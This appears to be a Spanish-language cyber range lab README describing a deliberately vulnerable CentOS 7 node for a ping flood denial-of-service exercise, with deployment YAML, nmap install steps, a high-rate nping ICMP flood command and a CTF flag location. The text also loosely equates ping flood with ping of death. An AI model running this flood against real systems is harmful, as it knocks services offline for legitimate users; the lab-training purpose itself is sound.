# Vulnerabilidad NN — Denegación de Servicios (Ping Flood)

**Nodo:** linux-target (CentOS 7)  ·  **Responsable:** Alan Martínez Schleske

## Qué es
* La Denegación de Servicio (DoS) es un ataque destinado a apagar una máquina o red, y tornarla inaaccesible para sus usuarios previstos. Lo logra inundando el objetivo con tráfico o enviándole información que desencadena un bloqueo. Esto priba a los usuarios legítimos (empleados, miembros o titulares de cuentas) del servicio o recurso que esperaban.
* Ping Flood o Ping de la Muerte es un tipo de DoS que se produce cuando un atacante bloques, desestabiliza o congela computadoras o servicios al dirigirse a ellos con paquetes de datos de gran tamaño. Este tipo de ataque generalmente se dirige y aprovecha de las debilidades heredadas que las organizaciones pueden haber parcheado.

## Cómo se despliega
- Archivos de esta carpeta que se suben con `copy_content`:
  - `setup.sh` → a `/root`
- `execute_program` corre `setup.sh`, que la deja lista.

## Bloque para el `cyber_range.yml`
```yaml
- copy_content:
  - src: /ruta/absoluta/vulns/linux/12_dos/setup.sh
    dst: /root
- execute_program:
  - program: /root/setup.sh
    interpreter: bash
```

## Cómo explotarla
Para explotar la vulnerabilidad, se requiere instalar `nmap` que incluye el comando `nping`, el cual envía paquetes ICMP simultáneos.

### Windows:

Descargar `nmap` desde la página oficial: [Página oficial de Nmap](https://nmap.org/download#windows)

### Linux:
#### Arch Linux y derivadas:

```bash
sudo pacman -S nmap
```

#### RHEL/Fedora Linux:

```bash
sudo dnf install nmap
```

#### Debian/Ubuntu y derivadas:

```bash
sudo apt install nmap
```

Después se ejecuta el siguiente comando para explotar la vulnerabilidad:

```bash
sudo nping --icmp -c 0 --rate 5000000 --data-length=1400 <ip_linux>
```

Para visualizar los efectos del ataque, véase la métrica `id` del renglón `%Cpu(s)` en el comando `top`.

## Evidencia / flag
La flag se encuentra en la configuración de las variables de `sysctl` (`/etc/sysctl.d/99-dos-poc.conf`) hasta el final del archivo, la cual está codificada en Base64.
